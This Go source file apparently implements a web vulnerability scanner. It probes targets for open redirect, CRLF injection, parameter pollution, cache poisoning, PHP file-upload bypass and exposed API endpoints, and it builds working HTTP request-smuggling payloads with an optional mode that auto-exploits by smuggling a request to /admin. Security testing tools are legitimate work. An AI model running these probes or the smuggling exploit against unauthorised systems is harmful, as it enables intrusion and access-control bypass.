package main

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/textproto"
	"net/url"
	"sort"
	"strings"
	"time"

	"gopkg.in/yaml.v3"
)

// --- clickjacking -----------------------------------------------------------

func clickjackingRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	res := newResult("clickjacking", rawURL)
	res["url"] = rawURL
	r := s.get(ctx, rawURL, nil)
	if !respOK(r) {
		return nil, requireReachable(r)
	}
	xfo := strings.TrimSpace(r.header("X-Frame-Options"))
	csp := strings.TrimSpace(r.header("Content-Security-Policy"))
	hasFrameAncestors := strings.Contains(strings.ToLower(csp), "frame-ancestors")
	res["x_frame_options"] = xfo
	res["csp"] = sanitizePreview(csp, 300)
	res["frame_ancestors"] = hasFrameAncestors
	lowXFO := strings.ToLower(xfo)
	weakXFO := lowXFO == "" || strings.Contains(lowXFO, "allowall") || strings.Contains(lowXFO, "allow-from")
	if weakXFO && !hasFrameAncestors {
		score := 0.58
		if lowXFO == "" {
			score = 0.62
		}
		addFinding(res, findingSpec{
			Type: "clickjacking", Severity: "medium", Title: "缺少点击劫持防护（X-Frame-Options / CSP frame-ancestors）",
			URL: rawURL, Evidence: fmt.Sprintf("X-Frame-Options=%q, CSP=%q", xfo, sanitizePreview(csp, 120)),
			ConfidenceScore: score,
		})
	} else if strings.Contains(strings.ToLower(csp), "frame-ancestors *") {
		addFinding(res, findingSpec{
			Type: "clickjacking", Severity: "medium", Title: "CSP frame-ancestors 允许任意站点嵌入",
			URL: rawURL, Evidence: "CSP frame-ancestors *",
			ConfidenceScore: 0.65,
		})
	}
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- open redirect ----------------------------------------------------------

func looksExternalRedirect(loc string) bool {
	low := strings.ToLower(strings.TrimSpace(loc))
	if low == "" {
		return false
	}
	return strings.Contains(low, "evil.example.com") || strings.HasPrefix(low, "javascript:") ||
		strings.HasPrefix(low, "data:") || strings.HasPrefix(low, "//evil") ||
		strings.Contains(low, "/\\evil.example.com")
}

func openRedirectRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "next")
	post := args.boolv("post")
	data := postDataMap(args)
	res := newResult("open-redirect", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	base := sendProbe(ctx, s, rawURL, param, "1", post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res["baseline_status"] = base.Status
	tried := 0
	var attempts []map[string]any
	for _, payload := range redirectPayloads {
		if ctx.Err() != nil {
			break
		}
		var r *httpResult
		if post {
			form := formFromData(data)
			if form == nil {
				form = map[string]string{}
			}
			form[param] = payload
			r = s.request(ctx, rawURL, reqOpts{Method: http.MethodPost, Form: form, NoRedirects: true})
		} else {
			u, berr := buildURLParam(rawURL, param, payload)
			if berr != nil {
				continue
			}
			r = s.request(ctx, u, reqOpts{NoRedirects: true})
		}
		tried++
		if !respOK(r) {
			continue
		}
		loc := r.header("Location")
		status := r.Status
		accepted := false
		evidence := ""
		if status >= 300 && status < 400 && looksExternalRedirect(loc) {
			accepted = true
			evidence = fmt.Sprintf("HTTP %d Location: %s", status, sanitizePreview(loc, 160))
		} else if status >= 200 && status < 300 {
			low := strings.ToLower(r.Text)
			if strings.Contains(low, "evil.example.com") &&
				(strings.Contains(low, "location") || strings.Contains(low, "refresh") || strings.Contains(low, "window.location")) {
				accepted = true
				evidence = "响应体出现跳转到 evil.example.com 的刷新/JS 逻辑"
			}
		}
		if tried <= 12 {
			attempts = append(attempts, map[string]any{
				"payload": sanitizePreview(payload, 120), "status": status,
				"location": sanitizePreview(loc, 120), "accepted": accepted,
			})
		}
		if accepted {
			addFinding(res, findingSpec{
				Type: "open_redirect", Severity: "medium", Title: "开放重定向",
				URL: rawURL, Param: param, Payload: payload, Evidence: evidence,
				ConfidenceScore: 0.8,
			})
			break
		}
	}
	res["attempts"] = tried
	res["results"] = attempts
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- CRLF injection ---------------------------------------------------------

func crlfInjectionRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	res := newResult("crlf-injection", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	base := sendProbe(ctx, s, rawURL, param, "1", post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	hasBaselineInjected := func(h http.Header) bool {
		for k := range h {
			if strings.Contains(strings.ToLower(k), "injected") {
				return true
			}
		}
		return false
	}
	baseInjected := hasBaselineInjected(base.Headers)
	tried := 0
	for _, payload := range crlfPayloads {
		if ctx.Err() != nil {
			break
		}
		tried++
		var r *httpResult
		if post {
			form := formFromData(data)
			if form == nil {
				form = map[string]string{}
			}
			form[param] = payload
			r = s.request(ctx, rawURL, reqOpts{Method: http.MethodPost, Form: form})
		} else {
			escaped := payload
			escaped = strings.ReplaceAll(escaped, "\r", "%0d")
			escaped = strings.ReplaceAll(escaped, "\n", "%0a")
			sep := "?"
			if strings.Contains(rawURL, "?") {
				sep = "&"
			}
			u := rawURL
			if !strings.HasSuffix(u, "?") && !strings.HasSuffix(u, "&") {
				u += sep
			}
			u += url.QueryEscape(param) + "=" + escaped
			r = s.request(ctx, u, reqOpts{NoRedirects: true})
		}
		if !respOK(r) {
			continue
		}
		evidence := ""
		for k, vals := range r.Headers {
			lk := strings.ToLower(k)
			if strings.Contains(lk, "injected") && !baseInjected {
				evidence = fmt.Sprintf("响应头 %s: %s", k, sanitizePreview(strings.Join(vals, ", "), 120))
				break
			}
		}
		if evidence == "" {
			for _, c := range r.Headers.Values("Set-Cookie") {
				if strings.Contains(strings.ToLower(c), "injected=1") && !strings.Contains(strings.ToLower(base.header("Set-Cookie")), "injected=1") {
					evidence = "Set-Cookie 被注入: " + sanitizePreview(c, 120)
					break
				}
			}
		}
		if evidence == "" && r.Status >= 300 && r.Status < 400 && strings.Contains(strings.ToLower(r.header("Location")), "x-injected") {
			evidence = "Location 被注入: " + sanitizePreview(r.header("Location"), 120)
		}
		if evidence != "" {
			addFinding(res, findingSpec{
				Type: "crlf_injection", Severity: "high", Title: "CRLF/响应头注入",
				URL: rawURL, Param: param, Payload: payload, Evidence: evidence,
				ConfidenceScore: 0.86,
			})
			break
		}
	}
	res["attempts"] = tried
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- HPP --------------------------------------------------------------------

func hppProbeURL(rawURL, param, payload string) string {
	sep := "?"
	if strings.Contains(rawURL, "?") {
		sep = "&"
	}
	u := rawURL
	if strings.HasSuffix(u, "?") || strings.HasSuffix(u, "&") {
		sep = ""
	}
	return u + sep + url.QueryEscape(param) + "=1&" + url.QueryEscape(param) + "=" + payload
}

func hppRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	res := newResult("hpp", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	base := sendProbe(ctx, s, rawURL, param, "1", post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	second := sendProbe(ctx, s, rawURL, param, "2", post, data)
	tried := 0
	var tests []map[string]any
	for _, payload := range hppPayloads {
		if ctx.Err() != nil {
			break
		}
		tried++
		var r *httpResult
		if post {
			vals := url.Values{}
			for k, v := range formFromData(data) {
				vals.Set(k, v)
			}
			vals.Add(param, "1")
			vals.Add(param, payload)
			r = s.postValues(ctx, rawURL, vals, nil)
		} else {
			r = s.get(ctx, hppProbeURL(rawURL, param, payload), nil)
		}
		if !respOK(r) {
			continue
		}
		changed := r.Status != base.Status || !similarResponse(base, r)
		entry := map[string]any{"payload": sanitizePreview(payload, 100), "status": r.Status, "changed": changed}
		tests = append(tests, entry)
		if !changed {
			continue
		}
		evidence := ""
		score := 0.0
		sev := "medium"
		if strings.Contains(respBody(r), payload) && !strings.Contains(respBody(base), payload) {
			evidence = "响应反射了第二个同名参数值: " + sanitizePreview(payload, 80)
			score = 0.62
			sev = "medium"
		} else if second != nil && respOK(second) && similarResponse(second, r) && !similarResponse(base, second) {
			evidence = "重复参数时服务端采用最后一个值（HPP 生效）"
			score = 0.55
			if strings.Contains(strings.ToLower(payload), "admin") || strings.Contains(strings.ToLower(payload), "debug") {
				score = 0.65
				sev = "high"
			}
		} else {
			evidence = fmt.Sprintf("重复参数引发响应变化（状态 %d -> %d）", base.Status, r.Status)
			score = 0.5
		}
		if evidence != "" {
			addFinding(res, findingSpec{
				Type: "hpp", Severity: sev, Title: "HTTP 参数污染（HPP）",
				URL: rawURL, Param: param, Payload: payload, Evidence: evidence,
				ConfidenceScore: score,
			})
			break
		}
	}
	res["attempts"] = tried
	res["tests"] = tests
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- web cache poisoning ----------------------------------------------------

func cacheStatusFrom(r *httpResult) map[string]string {
	out := map[string]string{}
	if r == nil || r.Headers == nil {
		return out
	}
	for _, h := range []string{"X-Cache", "CF-Cache-Status", "Age", "Via", "X-Served-By", "X-Cache-Status", "Cache-Control", "Vary"} {
		if v := r.header(h); v != "" {
			out[h] = sanitizePreview(v, 120)
		}
	}
	return out
}

func webCacheRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	res := newResult("web-cache", rawURL)
	res["url"] = rawURL
	base := s.get(ctx, rawURL, nil)
	if !respOK(base) {
		return nil, requireReachable(base)
	}
	res["cache_headers"] = cacheStatusFrom(base)
	res["tests"] = []map[string]any{}
	tried := 0
	for _, hdr := range cacheHeaders {
		if ctx.Err() != nil {
			break
		}
		for _, val := range cachePoisonValues[:2] {
			if ctx.Err() != nil || tried >= 12 {
				break
			}
			tried++
			prime := s.get(ctx, rawURL, map[string]string{hdr: val})
			followURL := rawURL
			follow := s.get(ctx, followURL, nil)
			entry := map[string]any{"header": hdr, "value": val, "prime_status": prime.Status, "follow_status": follow.Status}
			poisoned := false
			evidence := ""
			if respOK(follow) && respOK(base) && strings.Contains(follow.Text, val) && !strings.Contains(base.Text, val) {
				poisoned = true
				evidence = fmt.Sprintf("注入 %s: %s 后普通请求响应包含投毒值", hdr, val)
			}
			if !poisoned && respOK(follow) && absInt(len(follow.Body)-len(base.Body)) > 100 && bodySimilarity(base.Text, follow.Text) < 0.9 {
				low := strings.ToLower(follow.Text)
				if strings.Contains(low, strings.ToLower(val)) || strings.Contains(low, "evil.example.com") {
					poisoned = true
					evidence = fmt.Sprintf("注入 %s 后响应内容发生显著变化并出现投毒值", hdr)
				}
			}
			entry["poisoned"] = poisoned
			res["tests"] = append(res["tests"].([]map[string]any), entry)
			if poisoned {
				addFinding(res, findingSpec{
					Type: "web_cache_poisoning", Severity: "high", Title: "Web 缓存投毒",
					URL: rawURL, Evidence: evidence + "；" + respPreview(follow, 100),
					ConfidenceScore: 0.72,
					Details:         map[string]any{"header": hdr, "value": val},
				})
				break
			}
		}
		if res["vulnerable"].(bool) {
			break
		}
	}
	res["attempts"] = tried
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- file upload ------------------------------------------------------------

func uploadMultipart(ctx context.Context, s *httpSession, targetURL, field, filename, contentType, content string, extra map[string]string) *httpResult {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	for k, v := range extra {
		if k == "" || k == field {
			continue
		}
		_ = w.WriteField(k, v)
	}
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", fmt.Sprintf(`form-data; name="%s"; filename="%s"`, strings.ReplaceAll(field, `"`, ""), strings.ReplaceAll(filename, `"`, "")))
	h.Set("Content-Type", contentType)
	part, err := w.CreatePart(h)
	if err != nil {
		return &httpResult{Err: err}
	}
	if _, err := io.WriteString(part, content); err != nil {
		return &httpResult{Err: err}
	}
	_ = w.Close()
	return s.request(ctx, targetURL, reqOpts{
		Method:  http.MethodPost,
		RawBody: buf.Bytes(),
		Headers: map[string]string{"Content-Type": w.FormDataContentType()},
	})
}

func fileUploadRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	field := args.str("param", "file")
	target := rawURL
	extra := map[string]string{}
	page := s.get(ctx, rawURL, nil)
	if respOK(page) {
		for _, f := range extractHTMLForms(page.Text, rawURL) {
			if len(f.FileFields) > 0 {
				target = f.Action
				field = f.FileFields[0]
				extra = f.Hidden
				break
			}
		}
	}
	res := newResult("file-upload", rawURL)
	res["url"] = rawURL
	res["upload_url"] = target
	res["field"] = field
	res["attempts"] = []map[string]any{}
	baseline := uploadMultipart(ctx, s, target, field, "probe.invalid", "text/plain", "not-an-allowed-file", extra)
	if !respOK(baseline) {
		baseline = &httpResult{Status: 0, Text: "", Body: nil}
	}
	res["baseline_status"] = baseline.Status
	probeBody := `GIF89a;<?php echo "aimy_probe_123"; ?>`
	type upTest struct {
		name      string
		ext       string
		mime      string
		dangerous bool
	}
	tests := []upTest{
		{"php-mime-image", ".php", "image/jpeg", true},
		{"phtml-mime-png", ".phtml", "image/png", true},
		{"php5-octet", ".php5", "application/octet-stream", true},
		{"jsp-mime-gif", ".jsp", "image/gif", true},
		{"asp-mime-jpeg", ".asp", "image/jpeg", true},
		{"double-ext", ".php.jpg", "image/jpeg", true},
		{"plain-php", ".php", "application/x-php", true},
	}
	tried := 0
	for _, tc := range tests {
		if ctx.Err() != nil {
			break
		}
		tried++
		r := uploadMultipart(ctx, s, target, field, "aimy_probe"+tc.ext, tc.mime, probeBody, extra)
		if !respOK(r) {
			continue
		}
		low := strings.ToLower(r.Text)
		successMarker := strings.Contains(low, "success") || strings.Contains(low, "uploaded") ||
			strings.Contains(low, "成功") || strings.Contains(low, `"url"`) || strings.Contains(low, `"path"`) ||
			strings.Contains(low, "aimy_probe"+tc.ext)
		errorMarker := containsAnyFold(low, "not allowed", "invalid file", "unsupported", "only allow", "forbidden", "失败", "禁止", "不允许", "extension not", "mime")
		accepted := r.Status >= 200 && r.Status < 300 && !errorMarker &&
			(successMarker || baseline.Status == 0 || !similarResponse(baseline, r) || baseline.Status != r.Status)
		entry := map[string]any{
			"case": tc.name, "filename": "aimy_probe" + tc.ext, "content_type": tc.mime,
			"status": r.Status, "accepted": accepted, "preview": respPreview(r, 120),
		}
		res["attempts"] = append(res["attempts"].([]map[string]any), entry)
		if accepted {
			addFinding(res, findingSpec{
				Type: "file_upload", Severity: "high", Title: "文件上传绕过（危险扩展名可能被接受）",
				URL: target, Param: field, Payload: "aimy_probe" + tc.ext + " (" + tc.mime + ")",
				Evidence:        fmt.Sprintf("状态 %d，未出现拒绝特征；%s", r.Status, respPreview(r, 100)),
				ConfidenceScore: 0.7,
				Details:         map[string]any{"filename": "aimy_probe" + tc.ext, "content_type": tc.mime},
			})
			break
		}
	}
	res["attempts_count"] = tried
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- API surface ------------------------------------------------------------

func parseOpenAPISpec(data []byte) (map[string]any, bool) {
	var spec map[string]any
	dec := json.NewDecoder(bytes.NewReader(data))
	dec.UseNumber()
	if err := dec.Decode(&spec); err == nil && spec != nil {
		if _, ok := spec["paths"]; ok {
			return spec, true
		}
	}
	spec = nil
	if err := yaml.Unmarshal(data, &spec); err == nil && spec != nil {
		if _, ok := spec["paths"]; ok {
			return spec, true
		}
	}
	return nil, false
}

func boolField(m map[string]any, key string) bool {
	v, ok := m[key]
	if !ok || v == nil {
		return false
	}
	switch t := v.(type) {
	case []any:
		return len(t) > 0
	case map[string]any:
		return len(t) > 0
	case bool:
		return t
	}
	return false
}

func apiSurfaceRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	maxOps := clampInt(int(args.intv("max_operations", 40)), 1, 200)
	res := newResult("api-surface", rawURL)
	res["url"] = rawURL
	res["spec_found"] = false
	res["operations"] = []map[string]any{}
	res["spec_candidates"] = []string{}
	u, _ := validateHTTPURL(rawURL)
	origin := u.Scheme + "://" + u.Host
	var candidates []string
	lowPath := strings.ToLower(u.Path)
	if strings.HasSuffix(lowPath, ".json") || strings.HasSuffix(lowPath, ".yaml") || strings.HasSuffix(lowPath, ".yml") ||
		strings.Contains(lowPath, "swagger") || strings.Contains(lowPath, "openapi") || strings.Contains(lowPath, "api-docs") {
		candidates = append(candidates, rawURL)
	}
	for _, p := range apiSpecPaths {
		candidates = append(candidates, origin+p)
	}
	candidates = dedupeStrings(candidates)
	res["spec_candidates"] = limitStrings(candidates, 20)
	var spec map[string]any
	for _, cand := range candidates {
		r := s.get(ctx, cand, nil)
		if !respOK(r) || len(r.Body) == 0 || len(r.Body) > 3<<20 {
			continue
		}
		if sp, ok := parseOpenAPISpec(r.Body); ok {
			spec = sp
			res["spec_found"] = true
			res["spec_url"] = cand
			res["spec_status"] = r.Status
			break
		}
	}
	if spec == nil {
		res["notes"] = []string{"未发现可解析的 OpenAPI/Swagger 规范"}
		return finishResult(res), nil
	}
	globalAuth := boolField(spec, "security")
	paths, _ := spec["paths"].(map[string]any)
	pathKeys := make([]string, 0, len(paths))
	for p := range paths {
		pathKeys = append(pathKeys, p)
	}
	sort.Strings(pathKeys)
	probed := 0
	for _, p := range pathKeys {
		if probed >= maxOps || ctx.Err() != nil {
			break
		}
		item, _ := paths[p].(map[string]any)
		for _, method := range []string{"get", "post", "put", "patch", "delete"} {
			if probed >= maxOps || ctx.Err() != nil {
				break
			}
			op, ok := item[method].(map[string]any)
			if !ok {
				continue
			}
			authRequired := globalAuth
			if sec, exists := op["security"]; exists {
				if arr, ok := sec.([]any); ok {
					authRequired = len(arr) > 0
				}
			}
			path := p
			for strings.Contains(path, "{") {
				start := strings.Index(path, "{")
				end := strings.Index(path[start:], "}")
				if end < 0 {
					break
				}
				path = path[:start] + "1" + path[start+end+1:]
			}
			if !strings.HasPrefix(path, "/") {
				path = "/" + path
			}
			target := origin + path
			probed++
			reqHeaders := map[string]string{"Accept": "application/json"}
			r := s.request(ctx, target, reqOpts{Method: strings.ToUpper(method), Headers: reqHeaders})
			entry := map[string]any{
				"path": p, "method": strings.ToUpper(method), "operation_id": op["operationId"],
				"security_required": authRequired, "status": statusOf(r),
			}
			res["operations"] = append(res["operations"].([]map[string]any), entry)
			if authRequired && respOK(r) && r.Status >= 200 && r.Status < 300 && len(strings.TrimSpace(r.Text)) > 1 && !looksLikeLoginBody(r.Text) {
				low := strings.ToLower(r.Text)
				if !strings.Contains(low, "unauthorized") && !strings.Contains(low, "forbidden") && !strings.Contains(low, "login") {
					addFinding(res, findingSpec{
						Type: "api_anonymous_access", Severity: "medium", Title: "OpenAPI 声明需鉴权的接口可匿名访问",
						URL: target, Evidence: fmt.Sprintf("%s %s 无认证返回 %d: %s", strings.ToUpper(method), p, r.Status, respPreview(r, 120)),
						ConfidenceScore: 0.66,
						Details:         map[string]any{"method": strings.ToUpper(method), "path": p, "status": r.Status},
					})
				}
			}
		}
	}
	res["operations_tested"] = probed
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- HTTP request smuggling -------------------------------------------------

func rawHTTPExchange(ctx context.Context, rawURL string, payload []byte, timeout time.Duration) ([]byte, time.Duration, error) {
	u, err := validateHTTPURL(rawURL)
	if err != nil {
		return nil, 0, err
	}
	port := u.Port()
	if port == "" {
		if u.Scheme == "https" {
			port = "443"
		} else {
			port = "80"
		}
	}
	addr := net.JoinHostPort(u.Hostname(), port)
	start := time.Now()
	d := net.Dialer{Timeout: timeout}
	conn, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return nil, 0, err
	}
	defer conn.Close()
	if u.Scheme == "https" {
		tlsConn := tls.Client(conn, &tls.Config{
			ServerName:         u.Hostname(),
			InsecureSkipVerify: true, // #nosec G402 - lab targets commonly use self-signed certs
			MinVersion:         tls.VersionTLS12,
		})
		if err := tlsConn.HandshakeContext(ctx); err != nil {
			return nil, time.Since(start), err
		}
		conn = tlsConn
	}
	deadline := time.Now().Add(timeout)
	_ = conn.SetDeadline(deadline)
	if _, err := conn.Write(payload); err != nil {
		return nil, time.Since(start), err
	}
	var out []byte
	buf := make([]byte, 8192)
	for len(out) < 64<<10 {
		n, rerr := conn.Read(buf)
		if n > 0 {
			out = append(out, buf[:n]...)
		}
		if rerr != nil {
			if ne, ok := rerr.(net.Error); ok && ne.Timeout() {
				break
			}
			break
		}
	}
	return out, time.Since(start), nil
}

func smuggleRawPath(rawURL string) string {
	u, err := validateHTTPURL(rawURL)
	if err != nil || u.RequestURI() == "" {
		return "/"
	}
	return u.RequestURI()
}

func countHTTPResponses(data []byte) int {
	return strings.Count(strings.ToUpper(string(data)), "HTTP/1.")
}

func smugglingPayload(rawURL, variant, marker, attackBody string) []byte {
	u, _ := validateHTTPURL(rawURL)
	host := u.Host
	path := smuggleRawPath(rawURL)
	smuggled := attackBody
	if strings.TrimSpace(smuggled) == "" {
		smuggled = fmt.Sprintf("GET /%s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n", marker, host)
	}
	if !strings.HasSuffix(smuggled, "\r\n\r\n") {
		smuggled += "\r\n\r\n"
	}
	var b strings.Builder
	switch variant {
	case "clte":
		b.WriteString("POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n")
		b.WriteString("Content-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n")
		b.WriteString("1\r\nZ\r\n0\r\n\r\n")
		b.WriteString(smuggled)
	case "tecl":
		b.WriteString("POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n")
		b.WriteString("Content-Length: 6\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n")
		b.WriteString("0\r\n\r\nG")
		b.WriteString(smuggled)
	case "tete":
		b.WriteString("POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n")
		b.WriteString("Transfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\nConnection: keep-alive\r\n\r\n")
		b.WriteString("1\r\nZ\r\n0\r\n\r\n")
		b.WriteString(smuggled)
	default:
		b.WriteString(smuggled)
	}
	return []byte(b.String())
}

func smuggerCore(ctx context.Context, args callArgs, allowExploit bool) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	timeout := time.Duration(clampFloat(args.floatv("timeout", 5), 0.5, 15) * float64(time.Second))
	toolName := "smuggler"
	if !allowExploit {
		toolName = "smuggle"
	}
	res := newResult(toolName, rawURL)
	res["url"] = rawURL
	res["probes"] = []map[string]any{}
	// Baseline raw request.
	u, _ := validateHTTPURL(rawURL)
	host := u.Host
	baseRaw := []byte("GET " + smuggleRawPath(rawURL) + " HTTP/1.1\r\nHost: " + host + "\r\nConnection: close\r\n\r\n")
	baseResp, baseDur, berr := rawHTTPExchange(ctx, rawURL, baseRaw, timeout)
	baseRespCount := countHTTPResponses(baseResp)
	res["baseline"] = map[string]any{
		"status_lines": baseRespCount, "bytes": len(baseResp), "duration_ms": baseDur.Milliseconds(),
		"error": compileError(berr), "preview": sanitizePreview(string(baseResp), 120),
	}
	marker := "aimy-smuggled-" + randomID(6)
	attackBody := sanitizeSmuggleBody(args.str("attack_body", ""))
	for _, variant := range smugglingVariants {
		if ctx.Err() != nil {
			break
		}
		payload := smugglingPayload(rawURL, variant, marker, "")
		data, dur, rerr := rawHTTPExchange(ctx, rawURL, payload, timeout)
		lines := countHTTPResponses(data)
		text := string(data)
		entry := map[string]any{
			"variant": variant, "bytes": len(data), "status_lines": lines,
			"duration_ms": dur.Milliseconds(), "error": compileError(rerr),
			"preview": sanitizePreview(text, 160),
		}
		confirmed := false
		evidence := ""
		if lines >= baseRespCount+1 && lines >= 2 {
			confirmed = true
			evidence = fmt.Sprintf("%s 探针返回 %d 个 HTTP 响应（基线 %d）", variant, lines, baseRespCount)
		}
		if strings.Contains(strings.ToLower(text), strings.ToLower(marker)) {
			confirmed = true
			evidence = fmt.Sprintf("%s 探针响应包含走私请求标记 %s", variant, marker)
		}
		if rerr != nil && strings.Contains(strings.ToLower(rerr.Error()), "timeout") && lines > 0 && baseDur > 0 && dur > baseDur*3 {
			entry["suspicious_timeout"] = true
		}
		entry["confirmed"] = confirmed
		res["probes"] = append(res["probes"].([]map[string]any), entry)
		if confirmed {
			addFinding(res, findingSpec{
				Type: "http_smuggling", Severity: "high", Title: "HTTP 请求走私（" + variant + "）",
				URL: rawURL, Evidence: evidence,
				ConfidenceScore: 0.72,
				Details:         map[string]any{"variant": variant, "status_lines": lines},
			})
			res["smuggling_type"] = variant
			break
		}
	}
	// Additional checks: CL/TE ambiguity error may indicate strict parsing.
	if !res["vulnerable"].(bool) {
		for _, p := range res["probes"].([]map[string]any) {
			if p["error"] != "" && strings.Contains(strings.ToLower(fmt.Sprint(p["error"])), "timeout") {
				res["notes"] = appendAnyString(res["notes"], "可能存在走私/连接悬挂，需人工复核")
			}
		}
	}
	if allowExploit && res["vulnerable"].(bool) && args.boolv("exploit") {
		variant := res["smuggling_type"].(string)
		if attackBody == "" {
			attackBody = fmt.Sprintf("GET /admin HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n", host)
		}
		payload := smugglingPayload(rawURL, variant, marker, attackBody)
		data, dur, rerr := rawHTTPExchange(ctx, rawURL, payload, timeout)
		res["smuggling_exploit"] = map[string]any{
			"variant": variant, "status_lines": countHTTPResponses(data),
			"duration_ms": dur.Milliseconds(), "error": compileError(rerr),
			"preview": sanitizePreview(string(data), 200),
		}
	}
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func sanitizeSmuggleBody(s string) string {
	s = strings.ReplaceAll(s, "\x00", "")
	if len(s) > 4096 {
		s = s[:4096]
	}
	return s
}

func appendAnyString(v any, s string) []string {
	out, _ := v.([]string)
	return append(out, s)
}

func smugglerRun(ctx context.Context, args callArgs) (any, error) {
	return smuggerCore(ctx, args, true)
}

func smuggleRun(ctx context.Context, args callArgs) (any, error) {
	return smuggerCore(ctx, args, false)
}

// --- registration -----------------------------------------------------------

func webMiscTools() []toolDef {
	return []toolDef{
		netTool("clickjacking", "Clickjacking 检测（X-Frame-Options 与 CSP frame-ancestors）", []argSpec{urlArg()}, clickjackingRun),
		netTool("open-redirect", "开放重定向检测（多跳转参数载荷与 Location/Refresh 判定）", injectArgs("next"), openRedirectRun),
		netTool("crlf-injection", "CRLF / HTTP 响应头注入检测", injectArgs("q"), crlfInjectionRun),
		netTool("hpp", "HTTP 参数污染（HPP）检测", injectArgs("q"), hppRun),
		netTool("web-cache", "Web 缓存投毒/缓存键绕过检测", []argSpec{urlArg()}, webCacheRun),
		netTool("file-upload", "文件上传漏洞检测（危险扩展名与 MIME 绕过）", injectArgs("file"), fileUploadRun),
		netTool("api-surface", "OpenAPI/Swagger 攻击面枚举与匿名访问判定", []argSpec{
			urlArg(),
			intArg("max_operations", "最多探测接口数（默认 40）", false, 1, 200),
		}, apiSurfaceRun),
		netTool("smuggler", "HTTP 请求走私检测（CL.TE / TE.CL / TE.TE，可自动利用）", []argSpec{
			urlArg(),
			optBool("exploit", "检测到后自动发送走私利用请求"),
			optStr("attack_body", "走私请求体内容（可选）"),
		}, smugglerRun),
		netTool("smuggle", "HTTP 请求走私检测（兼容命令别名）", injectArgs(""), smuggleRun),
	}
}
